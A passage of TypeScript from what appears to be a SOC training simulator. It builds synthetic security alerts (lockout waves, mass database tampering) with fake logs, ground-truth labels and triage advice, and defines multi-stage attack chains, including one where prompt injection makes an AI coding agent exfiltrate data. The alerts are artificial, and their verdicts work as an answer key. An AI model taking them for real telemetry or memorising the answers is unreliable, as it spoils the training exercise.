      srcIP: srcIntIp, dstIP: dstIntIp, srcPort: 0, dstPort: 88, protocol: 'Kerberos',
      hostname: 'dc-01', username: `${hitCount} accounts`,
      rawLog: `${logTs(4)} KRB dc="dc-01" event=4740 lockouts=${hitCount} window_min=${smallCount} src_hosts="${srcIntIp},${srcIntIp}" per_account=${tinyCount} password_correct=0 pattern="alphabetical-iteration" service="none"`,
      mitreId: 'T1531', mitreName: 'Account Access Removal', mitreTactic: 'Impact',
      groundTruth: 'True Positive',
      triageGuide: 'Alphabetical iteration from a single internal host is automation, not users mistyping. Identify the host and process, block its Kerberos traffic, and check whether the wave is masking a targeted change elsewhere.',
      why: 'Lockout waves both deny service and conceal — helpdesk queues and log noise are cover for a quieter action. The alphabetical pattern proves automation; the source host is either compromised or hostile.',
      actions: ['Identify and isolate the lockout-source host', 'Check whether any service accounts were targeted among the noise', 'Audit recent password resets/group changes during the wave', 'Raise the lockout policy threshold temporarily if service impact continues'],
      enrichment: enrichmentFor('malicious'),
      }
    },
  },
  {
    key: 'impact-db-manipulation', type: 'Impact', source: 'DLP', severity: 'High', weight: 3,
    gen: (ctx) => {
      const srcIntIp = int(ctx)
      const dstIntIp = int(ctx)
      const victimHost = host(ctx)
      const victimUser = user(ctx)
      const eventCount = rr(2000,40000)
      return {
      type: 'Impact', source: 'DLP', severity: 'High',
      title: 'Mass database record modification by non-application account',
      description: `Database audit on ${victimHost} recorded ${eventCount} UPDATE statements in ${rr(5, 40)} minutes from ${victimUser} — an interactive account, not the application service principal. Affected tables: customers, transactions; the statements zero out ${pick(['phone', 'email', 'status'])} columns.`,
      srcIP: srcIntIp, dstIP: dstIntIp, srcPort: eport(), dstPort: 1433, protocol: 'TCP',
      hostname: victimHost, username: victimUser,
      rawLog: `ts=${logTs(6)} DBAUDIT host="${victimHost}" db="cust-prod" login="${victimUser}" app="${pick(['SSMS', 'dbeaver', 'sqlcmd'])}" statements=${eventCount} op="UPDATE" tables="customers,transactions" pattern="column-zeroing" rows_total=${rr(20000, 900000)} change_ticket="none" baseline="read-only"`,
      mitreId: 'T1565.001', mitreName: 'Data Manipulation: Stored Data Manipulation', mitreTactic: 'Impact',
      groundTruth: 'True Positive',
      triageGuide: 'Interactive mass-UPDATE from a human account outside change control is either sabotage or a compromised admin workstation. Snapshot the affected tables, trace the workstation, and evaluate restore options BEFORE more writes land.',
      why: 'Data manipulation attacks do not steal — they corrupt, which is worse to detect and recover. The audit trail exists; the race is between the response and the next batch of writes.',
      actions: ['Snapshot/preserve the affected tables immediately', 'Revoke the account\'s write access pending review', 'Isolate the source workstation and triage for compromise', 'Restore from verified backups if integrity cannot be proven'],
      enrichment: enrichmentFor('malicious'),
      }
    },
  },
]

// v121/v123: every template carries its public difficulty stamp — the
// Triage queue's Easy/Medium/Hard ladder. difficultyFor() resolves by
// program category → p1-/p2-/p3- tier prefix → type rules → group base.
// Stamped here (assembly time) so buildAlert copies it onto every alert.
import { difficultyFor, type TemplateGroup } from './template-difficulty'

const TEMPLATE_GROUPS: Array<[AlertTemplate[], TemplateGroup]> = [
  [ATTACK_TEMPLATES, 'attack'], [CATALOGUE_TEMPLATES, 'catalogue'], [NOISE_TEMPLATES, 'noise'],
  [PLAYBOOK_V16_TEMPLATES, 'playbook'], [GAPFILL_V24_TEMPLATES, 'gapfill'],
  [BATCH1_TEMPLATES, 'batch1'], [BATCH2_TEMPLATES, 'batch2'], [BATCH3_TEMPLATES, 'batch3'], [BATCH4_TEMPLATES, 'batch4'],
  // v104 tiered patterns (p1/p2/p3-): the seeded relay stories and tier
  // variants are catalogue citizens — buildAlert and the v79 email
  // registry see them like any batch template.
  [TIERED_PATTERN_TEMPLATES, 'catalogue'],
  // v215 BATCH 1 (A5): finance/AppSec+AI/endpoint banks.
  [BATCH215_FINANCE_TEMPLATES, 'catalogue'],
  [BATCH215_APPSEC_TEMPLATES, 'catalogue'],
  [BATCH215_ENDPOINT_TEMPLATES, 'catalogue'],
  // v602: the internet threat wave joins the catalogue as its own group so
  // difficultyFor can stamp its provenance and the dedup gate can audit it.
  [BATCH602_TEMPLATES, 'catalogue'],
]

export const ALERT_TEMPLATES: AlertTemplate[] = (() => {
  // v104: the tiered pattern corpus joins the catalogue — first listing
  // wins so no key appears twice (the tiered specs re-list some batch
  // template keys by design; their compiled form carries the tier data).
  const out: AlertTemplate[] = []
  const seen = new Set<string>()
  for (const [group, groupTag] of TEMPLATE_GROUPS) {
    for (const t of group) {
      if (seen.has(t.key)) continue
      seen.add(t.key)
      out.push({ ...t, difficulty: difficultyFor(t.key, groupTag, { category: metaForKey(t.key)?.category }) })
    }
  }
  return out
})()

// v72 ENG FIX: key index + lookup used by the detection engine's boot-time
// self-check (mini-services/soc-engine) and the training engine. Map lookup
// replaces the O(n) find-per-chain-step the pre-merge engine ran.
export const TEMPLATE_BY_KEY: ReadonlyMap<string, AlertTemplate> = new Map(
  ALERT_TEMPLATES.map((t) => [t.key, t]),
)
export function templateByKey(key: string): AlertTemplate | undefined {
  return TEMPLATE_BY_KEY.get(key)
}

// v63.2 ORDER FIX: variant assembly runs ONCE here, after every batch meta
// module has registered its anchored families — (1) expand each anchored
// family by its independent axes (spec 1B.4 combination bar), then
// (2) derive inherit-truth base variants for every remaining template.
// Previously the combinator ran at b1-meta import time, before b2/b3/b4
// registered, silently skipping their families.
registerExpandedVariants()
registerBaseVariantsForAll(ALERT_TEMPLATES)

// ============================================================
// ATTACK CHAINS — correlated multi-alert campaigns
// ============================================================
export interface ChainDef {
  key: string
  label: string
  /** v215 BATCH 1 (A2): seat eligibility band — an L1 seat NEVER
   *  draws L3-only chains. 'L1' = L1-eligible family (the classic
   *  phish→click→malware→C2, insider USB→cloud); 'L3' = deep/stealth
   *  chains (inside the L3 80% campaign budget). Default 'L3'. */
  band?: 'L1' | 'L2' | 'L3'
  steps: Array<{ template: string; delaySec: [number, number] }>
}

export const CHAINS: ChainDef[] = [ /* v60.1: core chains; NEW_CHAINS (b4) appended below */
  {
    key: 'recon-to-breach', label: 'Recon → Brute Force → Compromise → C2', band: 'L2',
    steps: [
      { template: 'port-scan', delaySec: [0, 0] },
      { template: 'ssh-bruteforce', delaySec: [3, 7] },
      { template: 'impossible-travel', delaySec: [4, 8] },
      { template: 'c2-beacon', delaySec: [5, 9] },
    ],
  },
  {
    key: 'phish-to-c2', label: 'Phishing → Click → Malware → C2', band: 'L1',
    steps: [
      { template: 'phishing-attachment', delaySec: [0, 0] },
      { template: 'phishing-url-click', delaySec: [3, 6] },
      { template: 'malware-dropper', delaySec: [4, 8] },
      { template: 'c2-beacon', delaySec: [5, 10] },
    ],
  },
  {
    key: 'ransomware-kill-chain', label: 'Phishing → Malware → Lateral → Ransomware', band: 'L3',
    steps: [
      { template: 'phishing-url-click', delaySec: [0, 0] },
      { template: 'malware-dropper', delaySec: [3, 6] },
      { template: 'lateral-psexec', delaySec: [4, 8] },
      { template: 'ransomware', delaySec: [4, 7] },
    ],
  },
  {
    key: 'insider-departure', label: 'Insider: USB copy → Cloud upload', band: 'L1',
    steps: [
      { template: 'insider-usb', delaySec: [0, 0] },
      { template: 'data-exfil', delaySec: [4, 8] },
    ],
  },
  {
    key: 'cloud-key-chain', label: 'Leaked CI key → Discovery → Exfil attempt', band: 'L2',
    steps: [
      { template: 'cloud-key', delaySec: [0, 0] },
      { template: 'data-exfil', delaySec: [4, 8] },
    ],
  },
  {
    key: 'identity-abuse', label: 'Phish → OAuth abuse → Mail exfil', band: 'L2',
    steps: [
      { template: 'phishing-url-click', delaySec: [0, 0] },
      { template: 'oauth-abuse', delaySec: [3, 6] },
      { template: 'data-exfil', delaySec: [4, 8] },
    ],
  },
  {
    key: 'cloud-takeover', label: 'MFA fatigue → Cloud console → Public bucket', band: 'L3',
    steps: [
      { template: 'mfa-fatigue', delaySec: [0, 0] },
      { template: 'cloud-suspicious-login', delaySec: [3, 6] },
      { template: 'public-storage', delaySec: [4, 8] },
    ],
  },
]

// v60.1 P1B.2: the ten new campaign chains (ransomware-via-VPN, BEC-AiTM,
// supply-chain→cloud, edge→webshell→lateral→exfil, helpdesk takeover,
// kerberoast→DCSync→golden-ticket, leaked-key→mining, insider→wiper,
// stealer→RDP→lateral, QR→AiTM→C2) — appended to the chain pool so
// startChain picks them up; definitions live in the b4 meta module
// (single-sourced, imported once).
CHAINS.push(...(NEW_CHAINS as unknown as ChainDef[]))

// v215 BATCH 1 (A5): three new campaign chains, seat-budgeted.
//  (a) exposed API → stolen partner token → whitelisted-server payout
//      fraud (L2, bfsi — the finance flagship chain);
//  (b) poisoned PR/ticket → T1698 indirect injection → T1700 agentic
//      exfil (L3, AI);
//  (c) ClickFix → dropper → C2 (L2 — the endpoint lure chain).
CHAINS.push(
  {
    key: 'exposed-api-payout-fraud', label: 'Exposed API → Stolen Partner Token → Whitelisted Payout Fraud', band: 'L2',
    steps: [
      { template: 'swagger-admin-exposed', delaySec: [0, 0] },
      { template: 'partner-bank-token-leak', delaySec: [4, 8] },
      { template: 'whitelisted-payout-fraud', delaySec: [4, 7] },
    ],
  },
  {
    key: 'poisoned-pr-ai-exfil', label: 'Poisoned PR/Ticket → Indirect Prompt Injection → AI Exfiltration', band: 'L3',
    steps: [
      { template: 'p3-supply-action-poison', delaySec: [0, 0] },
      { template: 'indirect-injection-ticket', delaySec: [4, 8] },
      { template: 'ai-exfil-coding-agent', delaySec: [4, 7] },
    ],
  },
  {
    key: 'clickfix-stealer-c2', label: 'ClickFix → Malware dropper → C2 beacon', band: 'L2',
    steps: [
      { template: 'clickfix-powershell', delaySec: [0, 0] },
      { template: 'malware-dropper', delaySec: [3, 6] },
      { template: 'c2-beacon', delaySec: [4, 8] },
    ],
  },
)

// v602: the 2025-2026 threat-wave chains — the stolen-session economy
// (lure → extension heist → cookie replay → thread-hijack BEC) and the
// AI-lure → QUIC C2 chain. Authored in catalogue-v602-meta with the wave.
CHAINS.push(...(BATCH602_CHAINS as unknown as ChainDef[]))

/** v215 BATCH 1 (A2): the chain's seat-eligibility band (authored band
 *  wins; fallback = the deepest step tierBand — an L3_DEEP step makes a
 *  chain L3, an L2 step makes it L2). */
export function chainBandOf(chain: ChainDef): 'L1' | 'L2' | 'L3' {
  if (chain.band) return chain.band
  let sawL2 = false
  for (const step of chain.steps) {
    const t = templateByKey(step.template)
    if (!t) continue
    const band = tierBandForKey(t.key, t.tierBand)
    if (band === 'L3_DEEP') return 'L3'
    if (band === 'L2' || band === 'L3_BASIC') sawL2 = true
  }
  return sawL2 ? 'L2' : 'L1'
}

/** v60 P1.3 (revised): weighted catalogue pick with anti-repeat
 *  sampling. `recent` is the caller's recent-history window (last K
 *  template keys): items inside it are down-weighted to 1/8 so the
 *  learner meets the whole catalogue, and when every candidate is in
 *  the window the pick falls back to plain weights (never throws).
 *  `rng` optional (module stream when omitted — legacy callers).
 *  Pure + deterministic given the rng and the window contents. */
export function weightedTemplate(rng?: Rng | (() => number), recent?: readonly string[]): AlertTemplate {
  const next = typeof rng === 'function' ? rng : rng ? () => rng.next() : rand
  const inWindow = recent?.length ? new Set(recent) : null
  const hits = inWindow ? ALERT_TEMPLATES.filter((t) => inWindow.has(t.key)).length : 0
  // v60.1 P1B.4 (final): WITHOUT-REPLACEMENT among non-window candidates
  // whenever any exist (uniform) — no template repeats within the window
  // (spec 1B.4). The frequency class still shapes the WEIGHTED draw that
  // runs when the window is empty or fully saturates the catalogue (pool
  // smaller than the window); in that saturated case window items are
  // down-weighted to 1/8. Pure + deterministic given rng and window.
  if (inWindow && hits > 0 && hits < ALERT_TEMPLATES.length) {
    const fresh = ALERT_TEMPLATES.filter((t) => !inWindow.has(t.key))
    if (fresh.length) return fresh[Math.floor(next() * fresh.length)]
  }
  const weightOf = (t: AlertTemplate) =>
    t.weight * frequencyMultiplier(frequencyOf(t.key)) * (inWindow?.has(t.key) ? 0.125 : 1)
  const total = ALERT_TEMPLATES.reduce((s, t) => s + weightOf(t), 0)
  let roll = next() * total
  for (const t of ALERT_TEMPLATES) {
    roll -= weightOf(t)
    if (roll <= 0) return t
  }
  return ALERT_TEMPLATES[0]
}

// v215 BATCH 1 (A6): placeholder sanitiser — after generation, no
// bare {word} braces may survive in the served strings (an authored
// slip would otherwise leak the template skeleton into a live
// alert). Known placeholder names get replaced by the alert's REAL
// entities; unknown single-word braces collapse to an honest dash.
// JSON objects in raw logs never match: their braces always contain
// quotes or colons, which the token pattern forbids.
const PLACEHOLDER_RE = /\{([a-zA-Z0-9_]{1,20})\}/g
function scrubPlaceholders(s: string, fill: Record<string, string>): string {
  return s.replace(PLACEHOLDER_RE, (m, name: string) => {
    const known = name.toLowerCase()
    for (const [k, v] of Object.entries(fill)) {
      if (known.includes(k) && v) return v
    }
    if (/^(n\d+|count|num|amount|total)$/.test(known)) return '12'
    return '—'
  })
}

// Wave-10 MITRE canonicalisation: 60 technique IDs carried
// inconsistent name/tactic pairs across templates. The bank's
// majority name/tactic per ID is canonical; buildAlert stamps
// it so every served alert agrees. (Authored gen() values are
// untouched for grading/history; the wire is consistent.)
let _mitreCanon: Map<string, { name: string; tactic: string }> | null = null
export function canonicalMitre(mitreId: string): { name: string; tactic: string } | undefined {
  if (!_mitreCanon) {
    const votes = new Map<string, Map<string, number>>()
    for (const t of ALERT_TEMPLATES) {
      const g = t.gen(undefined)
      if (!g.mitreId) continue
      const key = `${g.mitreName}\u0000${g.mitreTactic}`
      if (!votes.has(g.mitreId)) votes.set(g.mitreId, new Map())
      const m = votes.get(g.mitreId)!
      m.set(key, (m.get(key) ?? 0) + 1)
    }
    _mitreCanon = new Map()
    for (const [id, m] of votes) {
      const best = [...m.entries()].sort((a, b) => b[1] - a[1])[0]![0]
      const [name, tactic] = best.split('\u0000')
      _mitreCanon.set(id, { name: name!, tactic: tactic! })
    }
  }
  return _mitreCanon.get(mitreId)
}

export function buildAlert(t: AlertTemplate, ctx?: ChainContext, chainId?: string, chainLabel?: string): EngineAlert {
  // v60.1 P1B: variant application — the pick uses the MODULE rand stream
  // (pinned by setSeed), so same seed replays the same variants. A template
  // without variants keeps its authored presentation exactly.
  // v63.2: CHAIN steps keep the chain context's entities — the victim and
  // attacker infrastructure are the campaign's continuity (one user, one
  // infra pair across stages). A base variant's entity delta (a different
  // workstation/user) would break the chain story, so entity overrides are
  // dropped inside campaigns; detection-source deltas still apply.
  const v0 = pickVariant(t.key, rand)
  const v = ctx && v0?.entity ? { ...v0, entity: undefined } : v0
  const authored = t.gen(ctx)
  const content = v ? applyVariant(authored, v) : authored
  // v60 P1.1: the returning-adversary annotation travels as its OWN field so
  // the public/grading split can withhold it (difficulty policies) and the
  // platform re-joins it into the description server-side. UI text unchanged.
  const campaignNote = ctx?.campaignNote
  const createdAt = new Date().toISOString()
  const meta = metaForKey(t.key)
  const evidence = buildEvidence({ key: t.key, a: content, ctx, chainId, chainLabel, createdAt })
  // v120: the server stamps the investigation type + level suitability in
  // buildAlert — every alert carries them, matching the resolver exactly
  // (typeIdFor over templateKey → type label → category).
  const investigationType = typeIdFor(t.key, t.type, meta?.category ?? content.category)
  // v215 (A3): estate-aware product label — the authentic SOURCE is
  // preserved; only the product/vendor line retunes to the estate.
  const estate = (ctx?.estate ?? undefined) as EstateKey | undefined
  const prod = estate ? productLabelForEstate(content.source, estate) : productFor(content.source)
  const riskScore = riskScoreFor({
    severity: content.severity,
    confidence: meta?.confidence,
    intelVerdict: content.enrichment.intelHits.map((h) => h.verdict).join(' '),
    chain: !!chainId,
    assetRole: meta?.role,
  })
  const entities = entitiesForAlert({ ...content, endpoint: evidence.endpoint, file: evidence.file, email: evidence.email, cloud: evidence.cloud })
  const huntQueries = huntQueriesFor({ ...content, category: meta?.category, detectionRule: meta?.rule, entities })
  // v215 (A6): the sanitiser pass — catches authored placeholder slips
  // (the spec's exact set: {host} {user} {domain} {ip} {n1} …). Runs over
  // title/description/rawLog/triageGuide/why/actions BEFORE the packet
  // reads actions[0], so no skeleton leaks into the tier ladder either.
  const fill: Record<string, string> = {
    host: content.hostname, user: content.username, username: content.username,
    domain: content.hostname, ip: content.srcIP, srcip: content.srcIP,
  }
  const canon = content.mitreId ? canonicalMitre(content.mitreId) : undefined
  if (canon) { content.mitreName = canon.name; content.mitreTactic = canon.tactic }
  content.title = scrubPlaceholders(content.title, fill)
  // Wave-10: single-title templates rotate observation-framed
  // variants so the queue headline does not repeat verbatim.
  content.title = titleVariantFor(t.key, content.title,
    { hostname: content.hostname, username: content.username, source: content.source }, rand())
  content.description = scrubPlaceholders(content.description, fill)
  content.rawLog = scrubPlaceholders(content.rawLog, fill)
  content.triageGuide = scrubPlaceholders(content.triageGuide, fill)
  if (content.why) content.why = scrubPlaceholders(content.why, fill)
  if (content.actions?.length) content.actions = content.actions.map((x) => scrubPlaceholders(x, fill))

  // v215 (A1): the investigation packet — verdict-safe, built from the
  // alert's own entities + estate profile. Rides the public wire.
  const eventTimeIso = ctx?.stageEventTs ?? isoMinus(createdAt, rr(20, 90))
  const packet = buildPacket({
    key: t.key,
    type: content.type,
    source: content.source,
    product: prod.product,
    eventTime: eventTimeIso,
    detectionRule: meta?.rule,
    assetRole: meta?.role,
    zone: meta?.zone,
    category: meta?.category ?? content.category,
    username: content.username,
    hostname: content.hostname,
    srcIP: content.srcIP,
    dstIP: content.dstIP,
    chainLabel,
    levels: levelsForKey(t.key),
    actions: content.actions,
    corp: evidence.corp,
    estate,
    enrichment: content.enrichment,
    truthClass: content.groundTruth === 'True Positive' ? 'TP' : 'benign',
  })
  return {
    ...content,
    investigationType,
    // v215 BATCH 1: estate + tierBand + packet ride every built alert
    companyEstate: estate as string | undefined,
    tierBand: tierBandForKey(t.key, t.tierBand),
    packet,
    // v121: the public difficulty stamp rides every built alert (copied
    // from the template; survives both redaction paths — non-grading).
    difficulty: t.difficulty,
    id: `${makeAlertId()}-${hex(3)}`,
    chainId,
    chainLabel,
    createdAt,
    category: meta?.category,
    templateKey: t.key,
    levels: levelsForKey(t.key),
    detectionRule: meta?.rule,
    detectionConfidence: meta?.confidence,
    // original event time: the campaign's canonical stage time for chain
    // alerts (gold-standard clock), else shortly before detection (data
    // quality rule — never after the detection instant)
    eventTime: eventTimeIso,
    lastUpdated: createdAt,
    assetRole: meta?.role,
    networkZone: meta?.zone,
    deviceInfo: meta?.device,
    relatedUsers: evidence.correlation?.some((c) => c.field === 'target user')
      ? [content.username]
      : undefined,
    relatedAssets: evidence.correlation?.some((c) => c.field === 'target host')
      ? [content.hostname]
      : undefined,
    evidence,
    enrichment: {
      ...content.enrichment,
      enrichedAt: createdAt,
      detectionConfidence: meta?.confidence,
      intelProvider: content.enrichment.intelHits[0]?.source,
    },
    productVendor: prod.vendor,
    productName: prod.product,
    riskScore,
    entities,
    huntQueries,
    ...(campaignNote ? { campaignNote } : {}),
    ...(v ? { variantKey: `${t.key}#${v.key}`, variantTell: v.tell } : {}),
  }
}
